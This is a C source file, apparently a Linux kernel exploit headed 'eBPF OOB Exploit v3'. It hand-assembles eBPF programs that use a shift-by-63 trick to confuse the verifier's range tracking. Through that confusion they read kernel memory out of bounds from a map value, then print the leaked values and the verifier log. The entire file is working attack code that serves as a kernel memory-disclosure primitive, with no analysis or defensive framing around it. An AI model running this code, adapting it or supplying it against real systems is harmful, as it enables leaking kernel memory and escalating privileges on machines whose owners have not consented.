#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <errno.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;
char log_buf[32768];

int bpf_(int c, union bpf_attr *a, int s) {
    return syscall(__NR_bpf, c, a, s);
}

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n, int show_log) {
    union bpf_attr a = {
        .prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n,
        .license = (uint64_t)"GPL", .log_level = 2,
        .log_size = sizeof(log_buf), .log_buf = (uint64_t)log_buf
    };
    int r = bpf_(5, &a, sizeof(a));
    if (r < 0 || show_log) printf("Verifier (rc=%d):\n%s\n", r, log_buf);
    return r;
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d,
                        .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];

    p[n++] = I(0x62, 10, 0, -4, 0);  /* stxw [fp-4], 0 */
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int jmp_idx = n;
    p[n++] = I(0x15, 0, 0, 0, 0);

    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);

    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);

    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int jmp2_idx = n;
    p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    p[n++] = I(0x7b, 0, 8, 16, 0);

    int end_idx = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);

    p[jmp_idx].off = end_idx - jmp_idx - 1;
    p[jmp2_idx].off = end_idx - jmp2_idx - 1;

    return prog_l(p, n, 0);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0;
    uint64_t v[32] = {0};
    v[0] = 63;
    map_u(&k, v);

    int fd = oob_read(off);
    if (fd < 0) return 0;

    prog_r(fd);
    close(fd);

    map_l(&k, v);
    printf("  [debug] read: result=0x%lx, offset_used=0x%lx\n", v[1], v[2]);
    return v[1];
}

int main() {
    printf("=== eBPF OOB Exploit v3 ===\n");

    mfd = map_c();
    if (mfd < 0) {
        perror("map_create");
        return 1;
    }
    printf("[+] Map fd: %d\n", mfd);

    /* First, test with a value that should NOT trigger OOB */
    printf("\n[*] Test 1: shift by 0 (should NOT be OOB)...\n");
    {
        uint32_t k = 0;
        uint64_t v[32] = {0};
        v[0] = 0;  /* shift by 0: 1<<0=1, 1>>63=0, 0&off=0 */
        map_u(&k, v);
        int fd = oob_read(0x1000);
        if (fd < 0) {
            printf("  Program rejected\n");
        } else {
            prog_r(fd);
            close(fd);
            map_l(&k, v);
            printf("  result=0x%lx, offset_used=0x%lx\n", v[1], v[2]);
        }
    }

    /* Now test with shift by 63 (should trigger OOB) */
    printf("\n[*] Test 2: shift by 63 (should be OOB)...\n");
    {
        uint32_t k = 0;
        uint64_t v[32] = {0};
        v[0] = 63;  /* shift by 63: 1<<63=0x800..., arsh 63=-1, -1&off=off */
        map_u(&k, v);
        int fd = oob_read(0x1000);
        if (fd < 0) {
            printf("  Program rejected\n");
        } else {
            prog_r(fd);
            close(fd);
            map_l(&k, v);
            printf("  result=0x%lx, offset_used=0x%lx\n", v[1], v[2]);
        }
    }

    /* Show verifier log once */
    printf("\n[*] Verifier log for offset 0x1000:\n");
    {
        int n = 0;
        struct bpf_insn p[64];
        int64_t off = 0x1000;

        p[n++] = I(0x62, 10, 0, -4, 0);
        p[n++] = I(0x18, 1, 1, 0, mfd);
        p[n++] = I(0x00, 0, 0, 0, 0);
        p[n++] = I(0xbf, 2, 10, 0, 0);
        p[n++] = I(0x07, 2, 0, 0, -4);
        p[n++] = I(0x85, 0, 0, 0, 1);
        int jmp_idx = n;
        p[n++] = I(0x15, 0, 0, 0, 0);

        p[n++] = I(0xbf, 6, 0, 0, 0);
        p[n++] = I(0x79, 7, 6, 0, 0);
        p[n++] = I(0x57, 7, 0, 0, 0x3F);
        p[n++] = I(0xb7, 8, 0, 0, 1);
        p[n++] = I(0x6f, 8, 7, 0, 0);
        p[n++] = I(0xb7, 9, 0, 0, 63);
        p[n++] = I(0xcf, 8, 9, 0, 0);

        p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
        p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
        p[n++] = I(0x67, 2, 0, 0, 32);
        p[n++] = I(0x4f, 1, 2, 0, 0);
        p[n++] = I(0x5f, 8, 1, 0, 0);
        p[n++] = I(0x0f, 6, 8, 0, 0);
        p[n++] = I(0x79, 7, 6, 0, 0);

        p[n++] = I(0x18, 1, 1, 0, mfd);
        p[n++] = I(0x00, 0, 0, 0, 0);
        p[n++] = I(0xbf, 2, 10, 0, 0);
        p[n++] = I(0x07, 2, 0, 0, -4);
        p[n++] = I(0x85, 0, 0, 0, 1);
        int jmp2_idx = n;
        p[n++] = I(0x15, 0, 0, 0, 0);
        p[n++] = I(0x7b, 0, 7, 8, 0);
        p[n++] = I(0x7b, 0, 8, 16, 0);

        int end_idx = n;
        p[n++] = I(0xb7, 0, 0, 0, 0);
        p[n++] = I(0x95, 0, 0, 0, 0);

        p[jmp_idx].off = end_idx - jmp_idx - 1;
        p[jmp2_idx].off = end_idx - jmp2_idx - 1;

        prog_l(p, n, 1);
    }

    close(mfd);
    return 0;
}
